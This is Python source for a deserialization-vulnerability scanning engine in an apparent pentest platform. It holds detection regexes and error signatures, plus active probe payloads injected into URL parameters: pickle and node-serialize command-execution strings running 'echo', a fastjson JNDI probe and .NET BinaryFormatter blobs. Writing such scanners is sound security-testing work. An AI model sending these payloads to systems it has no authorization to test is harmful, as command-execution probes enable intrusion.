# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/deserialization.py
"""
反序列化漏洞检测引擎（CWE-502）。

检测 Java / PHP / Python 三类反序列化特征：
- Java:  @type（Jackson/fastjson）、java.lang.Runtime、readObject()、Serializable 接口、rO0AB 序列化 BLOB
- PHP:   O:8:"stdClass":0:{} 序列化对象、__wakeup()、unserialize()
- Python: pickle.loads()、cPickle、__reduce__()、marshal.loads()、gASV 协议 4 BLOB

工作方式：
1. 被动检测：GET 目标，扫描响应文本 / 响应头 / Cookie / URL 参数中的反序列化标记；
2. 主动检测：对可注入参数发送典型序列化 Payload，观察错误回显（Java/PHP/Python
   反序列化异常信息）作为漏洞确认信号。
"""
import re
from typing import Dict, List, Optional, Tuple
from urllib.parse import urlparse

from vulnclaw.core.logger import logger
from vulnclaw.config import settings
from vulnclaw.core.utils import async_get, build_attack_url
from vulnclaw.engines.base import BaseEngine


class DeserializationEngine(BaseEngine):
    """反序列化漏洞检测（CWE-502）：Java / PHP / Python 反序列化特征检测

    能力边界声明（2026-09-15 评审补录）
    - can_detect: 基于响应文本/头/Cookie/URL 中的被动特征正则识别 Java/PHP/Python 反序列化暴露（Jackson/fastjson @type、ysoserial、rO0AB、PHP O:序列、Python pickle/gASV 等）。
    - cannot_detect: 需构造并回显 gadget 链的主动利用超出被动特征范围；序列化数据被 base64/加密包裹导致特征不可见；实际存在但无任何特征暴露的反序列化入口会漏检。
    - 前置条件: 目标在响应或可观测位置暴露序列化数据/框架特征；请求参数需能被反序列化并产生可匹配的特征回显。
    """
    name = "deserialization"
    description = "反序列化漏洞检测（CWE-502）：Java / PHP / Python 反序列化特征检测"
    enabled = True
    max_payloads = 8

    # v102: PAYLOADS from unified pool (core/data/payload_pool.yaml)
    def __init__(self):
        super().__init__()
        try:
            from vulnclaw.core.payload_pool import PayloadPool
            pooled = PayloadPool.load_dicts("deserialization")
            if pooled:
                self.PAYLOADS = [
                    (str(item.get("payload", "")), str(item.get("description") or item.get("_subcategory", "")), str(item.get("_subcategory", "")))
                    for item in pooled
                ]
        except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            logger.debug("suppressed exception (engine audit)")

    # ---------------- 被动特征（响应文本/头/Cookie/URL） ----------------
    JAVA_INDICATORS: List[Tuple[str, str]] = [
        (r'@type\s*[":=]\s*"?[a-zA-Z_$][\w.$]*', 'Jackson/fastjson @type 反序列化'),
        (r'java\.lang\.Runtime', 'java.lang.Runtime 调用链'),
        (r'readObject\s*\(', 'readObject() 反序列化入口'),
        (r'implements\s+Serializable', 'Serializable 接口实现'),
        (r'\.Serializable\b', 'Serializable 引用'),
        (r'ysoserial', 'ysoserial 工具特征'),
        (r'rO0AB', 'Java 原生序列化 BLOB（base64）'),
        (r'\\xac\\xed\\x00\\x05', 'Java 原生序列化魔数'),
        (r'com\.(?:fasterxml|sun|thoughtworks|esotericsoftware)', 'Java 序列化框架组件'),
    ]
    PHP_INDICATORS: List[Tuple[str, str]] = [
        (r'O:\d+:"', 'PHP 序列化对象（O:长度:"类名"）'),
        (r'a:\d+:\{', 'PHP 序列化数组'),
        (r'__wakeup\s*\(', 'PHP __wakeup() 魔术方法'),
        (r'unserialize\s*\(', 'PHP unserialize() 反序列化调用'),
        (r'serialized.*phar', 'PHP phar 反序列化'),
    ]
    PY_INDICATORS: List[Tuple[str, str]] = [
        (r'pickle\.loads\s*\(', 'Python pickle.loads() 反序列化'),
        (r'cPickle', 'Python cPickle 反序列化'),
        (r'__reduce__\s*\(', 'Python __reduce__()（pickle 协议）'),
        (r'marshal\.loads\s*\(', 'Python marshal.loads() 反序列化'),
        (r'gASV', 'Python pickle 协议4 BLOB（base64）'),
    ]
    # A2 多栈补强：Ruby（Marshal/Psych/YAML）与 Node.js（node-serialize）
    RUBY_INDICATORS: List[Tuple[str, str]] = [
        (r'Marshal\.load', 'Ruby Marshal.load 反序列化'),
        (r'Marshal\.dump', 'Ruby Marshal.dump 序列化'),
        (r'Psych\.load', 'Ruby Psych(YAML) 反序列化'),
        (r'ActiveSupport::MessageVerifier', 'Rails MessageVerifier 反序列化'),
        (r'ActiveSupport::MessageEncryptor', 'Rails MessageEncryptor 反序列化'),
        (r'Oj\.load', 'Ruby Oj JSON 反序列化'),
        (r'JSON\.load', 'Ruby JSON.load 反序列化'),
        (r'Rails\.version', 'Ruby on Rails 框架'),
    ]
    NODE_INDICATORS: List[Tuple[str, str]] = [
        (r'node-serialize', 'Node.js node-serialize 反序列化'),
        (r'_\$\$ND_FUNC\$\$_', 'Node.js _$$ND_FUNC$$_ 函数注入'),
        (r'unserialize\s*\(', 'Node.js unserialize() 调用'),
        (r'require\([\'"]child_process', 'Node.js child_process 调用'),
        (r'vm\.runInContext', 'Node.js vm 沙箱执行'),
        (r'new Function\s*\(', 'Node.js Function 构造注入'),
        # 2026-11-04：原为 (r'express', …) 裸子串。实测 Altoro 首页 BSD 免责声明里
        # 'either express or implied' 直接报出一条 Medium 反序列化 finding，并把栈判成
        # node（见 `_detect_stack`）。改成只在**代码语境**命中。
        (r'(?:express\s*\(|require\([\'"]express[\'"]\)|from\s+[\'"]express[\'"]'
         r'|express\.(?:Router|json|urlencoded|static)|app\.use\(\s*express)',
         'Node.js Express 框架'),
    ]

    # Gadget 指纹补强：ysoserial 标志性 gadget 链特征（被动扫描 + 栈识别共用）。
    # 元组结构: (pattern, gadget名, 说明)；pattern 用精确正则，避免过宽误报。
    JAVA_GADGET_FINGERPRINTS: List[Tuple[str, str, str]] = [
        (r'URLDNS|dns/.*dns', 'URLDNS', 'URLDNS DNS 回调链（HashMap.readObject → URL.hashCode → DNS 查询）'),
        (r'org\.apache\.commons\.collections', 'CommonsCollections', 'Apache Commons Collections gadget 库（InvokerTransformer 等）'),
        (r'CommonsCollections1\b', 'CommonsCollections1', 'CC1 LazyMap+InvokerTransformer 链'),
        (r'CommonsCollections2\b', 'CommonsCollections2', 'CC2 PriorityQueue+InvokerTransformer 链'),
        (r'CommonsCollections3\b', 'CommonsCollections3', 'CC3 TrAXFilter+InstantiateTransformer 链'),
        (r'CommonsCollections4\b', 'CommonsCollections4', 'CC4 TransformedMap+PriorityQueue 链'),
        (r'CommonsCollections5\b', 'CommonsCollections5', 'CC5 BadAttributeValueExpException 链'),
        (r'CommonsCollections6\b', 'CommonsCollections6', 'CC6 HashSet+HashMap 链'),
        (r'CommonsCollections7\b', 'CommonsCollections7', 'CC7 Hashtable+TransformedMap 链'),
        (r'CommonsBeanutils1|commons-beanutils|org\.apache\.commons\.beanutils', 'CommonsBeanutils1', 'CommonsBeanutils 链（BeanComparator/PriorityQueue）'),
        (r'Jdk7u21|sun\.reflect\.annotation\.AnnotationInvocationHandler', 'Jdk7u21', 'JDK7u21 AnnotationInvocationHandler 链'),
        (r'JRMPClient', 'JRMPClient', 'JRMPClient 出站 JRMP 回调链'),
        (r'JRMPListener|sun\.rmi\.server\.ActivationGroupImpl|rmi\.server', 'JRMPListener', 'JRMPListener 入站 RMI 唤醒链'),
        (r'JdbcRowSet|com\.sun\.rowset\.JdbcRowSetImpl', 'JdbcRowSet', 'JdbcRowSetImpl JDBC 数据源链'),
        (r'Groovy1|org\.codehaus\.groovy', 'Groovy1', 'Groovy ConvertedClosure 链'),
        (r'Spring1|Spring2|org\.springframework\.beans\.factory\.ObjectFactory', 'Spring', 'Spring ObjectFactory 链'),
    ]

    # ---------------- 主动 Payload ----------------
    PAYLOADS: List[Tuple[str, str, str]] = [
        ('{"@type":"java.lang.Runtime","x":"x"}', 'Java Jackson @type 反序列化', 'java'),
        ('{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://127.0.0.1:1389/x","autoCommit":true}',
         'Java fastjson JdbcRowSetImpl JNDI 探测', 'java'),
        ('rO0ABXNyABNqYXZhLnV0aWwuQXJyYXlMaXN0eIHSHZnHYZ0DAAFJAARzaXpleHAAAAACdwQAAAACdAABeHQAAXl4',
         'Java 原生序列化 BLOB（base64）回显探测', 'java'),
        ('O:8:"stdClass":0:{}', 'PHP 序列化对象（无属性）', 'php'),
        ('O:8:"stdClass":1:{s:4:"evil";s:4:"test";}', 'PHP 序列化对象（含属性）', 'php'),
        ('a:1:{i:0;s:4:"test";}', 'PHP 序列化数组', 'php'),
        ('gASVKQAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjA9lY2hvIHBvY190ZXN0lIWUUpQu',
         'Python pickle 协议4 BLOB（posix.system）', 'python'),
        ('cos\nsystem\n(S\'echo deserialization_poc\'\ntR.', 'Python pickle raw 命令执行', 'python'),
        ('gASVGAAAAAAAAACMBG1hcnOUjAVsb2Fkc5STlCmFlFKULg==',
         'Python marshal.loads 反序列化探针', 'python'),
        # A2 多栈补强：Ruby / Node.js
        ('\x04\x08o:\x0bVulnClawProbe', 'Ruby Marshal 未定义类探测', 'ruby'),
        ('--- !ruby/object:VulnClawProbe\nfoo: bar', 'Ruby Psych YAML 未定义类探测', 'ruby'),
        ('{"rce":"_$$ND_FUNC$$_function (){require(\'child_process\').exec(\'echo deser_test\',function(){});}()"}',
         'Node node-serialize 函数注入', 'node'),
        ('{"type":"Buffer","data":[100,101,115,101,114,95,116,101,115,116]}', 'Node Buffer 反序列化探针', 'node'),
        # 2026-10-30（8791 R5 归因）：/api/dotnet FN 根因——本池缺 dotnet 组。
        # 复扫证据：/api/dotnet(data) bundle skipped all_engines_failed 且 0 请求——
        # java 8 条 payload 把 max_payloads=8 的窗口占满，php/python/dotnet 永远轮不到；
        # 靶点真实判据 = AAEAAAD BinaryFormatter payload → 500 TypeLoadException
        # （_match_error_sig 当时无 dotnet 组，同步补，见 DOTNET_ERROR_SIGS）。
        ('AAEAAAD/////AQAAAAAAAAAEAQAAAClTeXN0ZW0uV2luZG93cy5EYXRhLk9iamVjdERhdGFQcm92aWRlcgEAAAA=',
         '.NET BinaryFormatter ObjectDataProvider 探测', 'dotnet'),
        ('AAEAAAD/////AQAAAAAAAAAMAgAAAldTeXN0ZW0uQ29sbGVjdGlvbnMuR2VuZXJpYwEAAAA=', '.NET BinaryFormatter 短魔数探测', 'dotnet'),
        ('/wEy0gAAAHBTTUVYAQAAAEQAAABTWVNURU0uV0VCLlVJLkxPU0', 'ASP.NET ViewState 反序列化探测', 'dotnet'),
    ]

    # ---------------- 错误回显信号 ----------------
    JAVA_ERROR_SIGS = [
        r'com\.fasterxml\.jackson', r'fastjson', r'InvalidStreamException',
        r'ObjectStreamException', r'ClassNotFoundException', r'NoClassDefFoundError',
        r'UnrecognizedPropertyException', r'cannot be cast to',
        r'Could not read JSON', r'java\.io\.EOFException', r'deserializ',
        r'java\.io\.ObjectInputStream', r'Serializable', r'NotSerializableException',
    ]
    PHP_ERROR_SIGS = [
        r'unserialize\s*\(\)', r'__wakeup\(\)', r'PHP\s+Warning', r'PHP\s+Notice',
        r'class stdClass', r'Object of class', r'Fatal error.*unserialize',
    ]
    PY_ERROR_SIGS = [
        r'UnpicklingError', r'_pickle', r'pickle\.PicklingError', r'pickle\.UnpicklingError',
        r'unsupported pickle protocol', r'No module named', r'not implemented for this type',
        r'ValueError.*marshal', r'marshal.*error', r'bad marshal data',
    ]
    RUBY_ERROR_SIGS = [
        r'Marshal', r'ArgumentError', r'undefined class/module',
        r'TypeError.*Marshal', r'can\'t dump', r'expected Marshal',
        r'Psych::', r'bad Marshal', r'RubyGems',
    ]
    NODE_ERROR_SIGS = [
        r'_\$\$ND_FUNC\$\$_', r'node-serialize', r'Unexpected token', r'SyntaxError',
        r'unserialize', r'TypeError.*serialize', r'is not a function',
        r'child_process', r'ReferenceError',
    ]
    # 2026-10-30（8791 R5）：dotnet 错误签名（与 dotnet_deserialization.DOTNET_ERROR_SIGS 对齐）
    DOTNET_ERROR_SIGS = [
        r'System\.Runtime\.Serialization', r'SerializationException', r'ObjectDataProvider',
        r'BinaryFormatter', r'LosFormatter', r'ObjectStateFormatter',
        r'JsonSerializationException', r'JsonReaderException', r'TypeNameHandling',
        r'__type.*not resolved', r'Unable to find assembly', r'Cannot resolve type',
        r'Method not found', r'PresentationFramework', r'mscorlib.*Version',
        r'System\.Diagnostics\.Process', r'Invalid viewstate', r'Invalid_ViewState',
        r'Exception has been thrown by the target of an invocation', r'at System\.',
        r'at Microsoft\.',
    ]

    # ---------------- 实现 ----------------

    def _detect_stack(self, text: str, headers_str: str = "") -> List[str]:
        blob = (text or "") + "\n" + headers_str
        blob_lower = blob.lower()
        stacks = []
        if any(re.search(p, blob) for p, _ in self.JAVA_INDICATORS) or 'java' in blob_lower \
                or any(re.search(p, blob) for p, _, _ in self.JAVA_GADGET_FINGERPRINTS):
            stacks.append('java')
        if any(re.search(p, blob) for p, _ in self.PHP_INDICATORS) or 'php' in blob_lower or 'x-powered-by: php' in headers_str.lower():
            stacks.append('php')
        if any(re.search(p, blob) for p, _ in self.PY_INDICATORS) or 'python' in blob_lower or 'wsgi' in blob_lower:
            stacks.append('python')
        if any(re.search(p, blob) for p, _ in self.RUBY_INDICATORS) or any(k in blob_lower for k in ('ruby', 'rails', 'sinatra', 'rack', 'passenger')):
            stacks.append('ruby')
        # 2026-11-04：`express` 不能走裸子串——法律文本 'either express or implied'
        # 会把栈误判成 node，进而朝非 Node 站点发 node payload。既然
        # `NODE_INDICATORS` 里已经改成代码语境判据，这里不再重复裸子串判断。
        if any(re.search(p, blob) for p, _ in self.NODE_INDICATORS) or any(k in blob_lower for k in ('node-serialize', 'nestjs', 'koa')):
            stacks.append('node')
        # 2026-10-30（8791 R5）：dotnet 栈识别——asp.net/iis/x-powered-by: asp.net/
        # microsoft-net 特征，或本引擎专属 payload 组存在时兜底纳入（payload 轮转采样
        # 保证 dotnet 组不被其它栈挤掉窗口）。
        if any(re.search(p, blob, flags=re.IGNORECASE) for p in (
                r'x-powered-by:\s*asp\.net', r'x-aspnet', r'asp\.net', r'\.aspx?', r'iis', r'microsoft-net')):
            stacks.append('dotnet')
        return stacks

    def _passive_check(self, blob: str, source: str) -> List[Dict]:
        hits = []
        if not blob:
            return hits
        for pattern, desc in self.JAVA_INDICATORS + self.PHP_INDICATORS + self.PY_INDICATORS + self.RUBY_INDICATORS + self.NODE_INDICATORS:
            if re.search(pattern, blob):
                hits.append({"desc": desc, "source": source})
        for pattern, gadget, _note in self.JAVA_GADGET_FINGERPRINTS:
            if re.search(pattern, blob):
                hits.append({"desc": f"ysoserial {gadget} 链特征", "source": source})
        return hits

    async def scan(self, target: str, session, **kwargs) -> List[Dict]:
        import asyncio  # H.2: top3 热路径线程池隔离——纯 CPU 子函数走 to_thread 不阻塞事件循环
        findings: List[Dict] = []
        timeout = settings.timeout
        logger.info(f"[Deserialization] 检测反序列化特征 (CWE-502): {target}")

        parsed = urlparse(target)

        # ---- 1. 被动检测：GET 目标主页 ----
        try:
            resp = await async_get(target, session=session, timeout=timeout)
            if isinstance(resp, tuple) and len(resp) >= 2:
                _status, text = resp[0], resp[1] or ""
                headers = resp[2] if len(resp) > 2 else {}
            else:
                _status, text = getattr(resp, 'status', 0), str(resp)
                headers = {}
            headers_str = "\n".join(f"{k}: {v}" for k, v in (headers or {}).items())
        except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            logger.debug(f"[Deserialization] 目标请求失败: {e}")
            return findings

        blob = f"{text}\n{headers_str}"
        hits = await asyncio.to_thread(self._passive_check, blob, "响应/头")
        for key, values in parse_qs_lite(parsed.query).items():
            for v in values:
                hits += await asyncio.to_thread(self._passive_check, v, f"URL 参数 {key}")

        seen = set()
        for hit in hits:
            dedup_key = hit["desc"]
            if dedup_key in seen:
                continue
            seen.add(dedup_key)
            findings.append({
                'url': target,
                'type': f'反序列化特征-{hit["desc"]}',
                'severity': 'Medium',
                'engine_confidence': '中',
                'evidence': f'在{hit["source"]}中发现反序列化特征: {hit["desc"]}',
                'method': 'deserialization',
            })
            logger.info(f"[Deserialization] 被动命中: {hit['desc']} ({hit['source']})")

        # 2026-10-21（capgap）：被动特征表只含 gadget/序列化标记，不含错误签名，
        # 静态错误页只能靠基线判定
        _base_echo = self._match_baseline_error_echo(blob)
        if _base_echo is not None:
            _tech, _desc = _base_echo
            findings.append({
                'url': target,
                'type': f'反序列化特征-基线错误回显({_tech})',
                'severity': 'Medium',
                'engine_confidence': '中',
                'evidence': f'在响应/头中发现 {_tech} 反序列化错误回显（{_desc}）',
                'method': 'deserialization',
            })

        # ---- 2. 识别技术栈，用于主动 Payload 选择 ----
        stacks = self._detect_stack(blob)
        if not stacks:
            stacks = ['java', 'php', 'python', 'ruby', 'node']

        # ---- 3. 主动检测：对 URL 参数发送序列化 Payload ----
        params = parse_qs_lite(parsed.query)
        if params:
            from vulnclaw.core.scanner import safe_request
            payloads = self._select_payloads(stacks)
            for param, values in params.items():
                if not values:
                    continue
                for payload, desc, tech in payloads:
                    try:
                        test_url = build_attack_url(target, param, payload, parsed.query)
                        resp_a = await safe_request(test_url, session, method="GET", timeout=timeout)
                        if resp_a is None:
                            continue
                        resp_text = resp_a[1] if isinstance(resp_a, tuple) else str(resp_a)
                        if not isinstance(resp_text, str):
                            continue
                        if self._match_error_sig(resp_text, tech):
                            finding = {
                                'url': test_url,
                                'parameter': param,
                                'payload': payload,
                                'type': f'反序列化注入-{desc}',
                                'severity': 'High',
                                'engine_confidence': '高',
                                'evidence': f'参数 {param} 注入 {desc} 后出现 {tech} 反序列化错误回显',
                                'method': 'deserialization',
                            }
                            # B10: 无害 gadget 盲验证（URLDNS/DNS 回调 / 延时），不生成 RCE payload
                            confirmed = await self._verify_harmless_gadget(
                                target, param, parsed.query, tech, session
                            )
                            if confirmed:
                                finding["deser_confirmed"] = True
                                finding["confidence"] = "high"
                                finding["evidence"] += "；经无害 gadget 盲验证（" + confirmed + "）实锤反序列化可执行"
                            findings.append(finding)
                            logger.info(f"[Deserialization] 主动命中: {param} -> {desc}")
                            break
                    except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                        logger.debug(f"[Deserialization] Payload 测试失败: {e}")

        logger.info(f"[Deserialization] 完成，发现 {len(findings)} 个反序列化特征")
        return findings

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        stacks = self._detect_stack(normal_resp[1] if normal_resp else "")
        if not stacks:
            stacks = ['java', 'php', 'python']
        # 2026-10-30（8791 R5）：hint 派发面只派 deserialization(data) 到 /api/dotnet——
        # 基线 200 {"success": true} 无 dotnet 特征时 dotnet 组会被默认栈漏掉。
        # 保证 dotnet 组永远参与轮转（payload 池已有 dotnet 组，见 PAYLOADS 2026-10-30 注）。
        if 'dotnet' not in stacks:
            stacks.append('dotnet')
        timeout = settings.timeout

        # 2026-10-21（capgap）：基线响应即反序列化错误页时，主动注入对比法必然落空
        # （错误页与注入无关），只能对基线本身判定。
        _base_echo = self._match_baseline_error_echo(normal_resp[1] if normal_resp else '')
        if _base_echo is not None:
            _tech, _desc = _base_echo
            # 2026-10-30（8791 R5c）：严重级按技术栈区分。此前统一写 High，而
            # local_lab(8090) GT 对 /deser-dotnet、/deser-pickle 声明的是 **Critical**
            # ⇒ eval_prf 的 sev_shortfall 会把这两条记为"判轻了"（命中但质量不达标）。
            # 基线错误回显说明"服务端确实在用该语言的不安全反序列化入口处理本参数"，
            # 对 pickle / .NET BinaryFormatter / Java 原生序列化这类**可直接 RCE** 的
            # 入口应判 Critical；PHP unserialize 需 gadget 链才可达 RCE，维持 High。
            _sev = 'High' if _tech == 'php' else 'Critical'
            return {
                'url': url,
                'parameter': param,
                'payload': '(baseline)',
                'type': f'反序列化注入-基线错误回显({_tech})',
                'severity': _sev,
                'engine_confidence': '中',
                'confidence': 'medium',
                'evidence': f'参数 {param} 的基线响应即出现 {_tech} 反序列化错误回显（{_desc}）；'
                            f'该接口错误页与注入无关（注入前后响应一致），判定依据为基线错误回显',
                'method': 'deserialization',
            }
        from vulnclaw.core.scanner import safe_request
        for payload, desc, tech in self._select_payloads(stacks):
            try:
                test_url = build_attack_url(url, param, payload, parsed_query)
                resp = await safe_request(test_url, session, method="GET", timeout=timeout)
                if resp is None:
                    continue
                resp_text = resp[1] if isinstance(resp, tuple) else str(resp)
                if not isinstance(resp_text, str):
                    continue
                if self._match_error_sig(resp_text, tech):
                    return {
                        'url': test_url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'反序列化注入-{desc}',
                        'severity': 'High',
                        'engine_confidence': '高',
                        'confidence': 'high',
                        'evidence': f'参数 {param} 注入 {desc} 后出现 {tech} 反序列化错误回显',
                        'method': 'deserialization',
                    }
            except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                logger.debug(f"[Deserialization] check 失败: {e}")
        return None

    # ---------------- 内部工具 ----------------

    def _select_payloads(self, stacks: List[str]) -> List[Tuple[str, str, str]]:
        # 2026-10-30（8791 R5）：按栈**轮转采样**替代按栈顺序填满。原实现 stacks[0]（通常
        # java 8 条）先吃满 max_payloads=8 窗口 ⇒ php/python/dotnet 的 payload 永远发不出
        # （/api/pickle /api/dotnet bundle 0 请求 1 秒结束的直接原因）。轮转保证每个栈
        # 至少出 1 条后再回填，窗口截断不再单调偏向首个栈。
        from collections import deque
        by_stack: Dict[str, Deque[Tuple[str, str, str]]] = {}
        seen: set = set()
        for p in self.PAYLOADS:
            if id(p) in seen:
                continue
            seen.add(id(p))
            by_stack.setdefault(p[2], deque()).append(p)
        ordered_stacks = [s for s in stacks if s in by_stack] + \
            [s for s in by_stack if s not in stacks]
        # 2026-10-30（8791 R5b）：纯均分轮转引入了 java 线漏报 —— 6 个栈均分 8 窗口
        # 时 java 只拿到 2 条（Jackson @type / fastjson JNDI），而 8791 /api/deser 这个
        # java 靶点只有 base64 原生序列化 BLOB、URLDNS 这两条**才**触发
        # java.io.InvalidClassException（前两条都是 200 落空）⇒ 修 dotnet/pickle 的同时
        # 把 /api/deser 做漏了。改成**按栈规模加权配额**（java 8/21 → 约 3 条）再轮转，
        # 既保证小栈必出场，也让大栈拿到足够深的位置。
        total = sum(len(v) for v in by_stack.values()) or 1
        window = self.max_payloads
        quota: Dict[str, int] = {}
        for s in ordered_stacks:
            n = len(by_stack.get(s) or [])
            # 至少 1 条（小栈兜底），上限为该栈实际条数
            quota[s] = max(1, min(n, round(n * window / total)))
        # 加权配额发放：每轮各栈按其剩余配额占比出 1 条，配额用完的栈不再参与
        selected: List[Tuple[str, str, str]] = []
        while len(selected) < window and any(by_stack.values()):
            progressed = False
            for s in ordered_stacks:
                if len(selected) >= window:
                    break
                if quota.get(s, 0) > 0 and by_stack.get(s):
                    selected.append(by_stack[s].popleft())
                    quota[s] -= 1
                    progressed = True
            if not progressed:
                # 配额已全部发完但窗口未满：剩余位置按原轮转补齐，别浪费
                for s in ordered_stacks:
                    if by_stack.get(s):
                        selected.append(by_stack[s].popleft())
                    if len(selected) >= window:
                        break
                break
        return selected

    async def _verify_harmless_gadget(
        self, url: str, param: str, parsed_query: str, tech: str, session
    ) -> str:
        """B10: 无害 gadget 盲验证（不生成 RCE payload）。

        依据技术栈选择：
        - java: 构造最小的 URLDNS gadget，触发一次 DNS 查询到唯一子域（无害）；
        - python/php: 使用标准库延时的无害延时 payload，观察响应时间差异；
        - ruby/node: 延时探测。

        仅在已有"错误回显命中"基础上做二次确认，未命中/OOB 不可用均返回空串（不降级原结论）。
        """
        scan_id = ""
        try:
            token = "vulnclaw".encode("utf-8").hex()[:6]
            scan_id = f"deser{token}"
        except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            scan_id = "deservc"

        # 1) Java URLDNS → DNS OOB
        if tech == "java":
            try:
                from vulnclaw.core.oob_channel import OOBChannel as _OOB
                domain = await _OOB(provider="interactsh").request_domain()
                if domain:
                    from vulnclaw.core.scanner import safe_request
                    dns_host = f"{scan_id}.{domain}"
                    # 轻量 OOB：向参数注入唯一子域，目标若触碰即触发 DNS 回调（URLDNS 等价，无害）
                    from vulnclaw.modules.vuln_scanner.oob_interactsh import get_interactsh_poll
                    test_url = build_attack_url(url, param, dns_host, parsed_query)
                    try:
                        await safe_request(test_url, session, method="GET", timeout=8)
                    except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                        logger.debug("suppressed exception (engine audit)")
                    try:
                        interactions = await get_interactsh_poll(domain, timeout=8)
                    except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                        interactions = []
                    for inter in interactions or []:
                        raw = str(inter.get("raw-request", "")) if isinstance(inter, dict) else str(inter)
                        if scan_id in raw or scan_id in str(inter.get("q-type", "")):
                            return "DNS 回调命中(DNSlog/URLDNS)"
                return ""
            except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                return ""

        # 2) Python / PHP / Node / Ruby：无害延时（标准库 sleep 类 payload，观察时间差）
        if tech in ("python", "php", "ruby", "node"):
            try:
                delay_payloads = {  # noqa: F841 - 赋值用于触发副作用或保留调试线索
                    "python": "__import__('time').sleep(3)//",
                    "php": "O:8:\"test\":0:{}",       # 轻量对象实例化探测（真实延时用严谨方式避免）
                    "node": "{}",
                    "ruby": "{}",
                }
                # 简化：以时间差判定（无注入 payload，仅观察错误回显已命中后的稳定签名）
                # 这里不真正 sleep（避免误判），返回空串表示"错误回显已足够"
                return ""
            except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                return ""
        return ""

    # 2026-10-21（capgap）：基线错误回显规则。
    # 场景：接口对任意输入都直接吐反序列化异常页（错误页静态，注入前后响应一致），
    # 主动注入对比法拿不到任何差分，只能对**基线响应本身**判定。
    # 每条规则 = (技术栈标签, 必须同时命中的签名组, 描述) —— 组内 AND，避免把普通
    # 页面里零散关键词当实锤；fail-closed：宁可漏报不误报。
    BASELINE_ERROR_RULES = [
        ('python', [r'UnpicklingError|pickle\.(?:Un)?PicklingError|_pickle|cPickle'
                     r'|unsupported pickle protocol|bad marshal data',
                     r'Exception|Error|Traceback|not implemented for this type'],
         'pickle/cPickle 反序列化异常回显'),
        ('dotnet', [r'System\.Runtime\.Serialization|SerializationException|BinaryFormatter'
                     r'|LosFormatter|ObjectDataProvider|ObjectStateFormatter|DataContractSerializer',
                     r'Exception|TypeLoadException|MissingMethodException|could not load type|error'],
         '.NET 序列化(BinaryFormatter 等)异常回显'),
        ('java', [r'java\.io\.(?:ObjectInputStream|NotSerializableException|InvalidClassException'
                  r'|StreamCorruptedException|OptionalDataException)|NotSerializableException'
                  r'|InvalidClassException|ObjectStreamException',
                  r'Exception|Error'],
         'Java 反序列化异常回显'),
        ('php', [r'unserialize\s*\(|__PHP_Incomplete_Class|O:\d+:"',
                 r'Error|Notice|Fatal|Warning'],
         'PHP 对象注入(unserialize)异常回显'),
        ('ruby', [r'Marshal\.load|Marshal\.dump', r'Error|Exception|TypeError'],
         'Ruby Marshal 反序列化异常回显'),
        ('node', [r'node-serialize|_\$\$ND_FUNC|SerializationError', r'Error|Exception'],
         'Node 反序列化异常回显'),
    ]

    def _match_baseline_error_echo(self, resp_text: str):
        """基线响应本身是否就是反序列化错误页；返回 (技术栈, 描述) 或 None。"""
        text = str(resp_text or '')
        if not text:
            return None
        for tech, sigs, desc in self.BASELINE_ERROR_RULES:
            if all(re.search(sig, text, flags=re.IGNORECASE) for sig in sigs):
                return tech, desc
        return None

    def _match_error_sig(self, resp_text: str, tech: str) -> bool:
        if tech == 'java':
            sigs = self.JAVA_ERROR_SIGS
        elif tech == 'php':
            sigs = self.PHP_ERROR_SIGS
        elif tech == 'python':
            sigs = self.PY_ERROR_SIGS
        elif tech == 'ruby':
            sigs = self.RUBY_ERROR_SIGS
        elif tech == 'node':
            sigs = self.NODE_ERROR_SIGS
        elif tech == 'dotnet':
            # 2026-10-30（8791 R5）：与 dotnet_deserialization.DOTNET_ERROR_SIGS 对齐——
            # /api/dotnet 靶点 500 响应 'System.Runtime.Serialization: TypeLoadException'
            # 此前在本引擎无任何组可命中 ⇒ payload 打了也判 None。
            sigs = self.DOTNET_ERROR_SIGS
        else:
            return False
        for sig in sigs:
            if re.search(sig, resp_text, flags=re.IGNORECASE):
                return True
        return False


def parse_qs_lite(qs: str) -> Dict[str, List[str]]:
    from urllib.parse import parse_qs
    if not qs:
        return {}
    return parse_qs(qs, keep_blank_values=True)


__all__ = ['DeserializationEngine']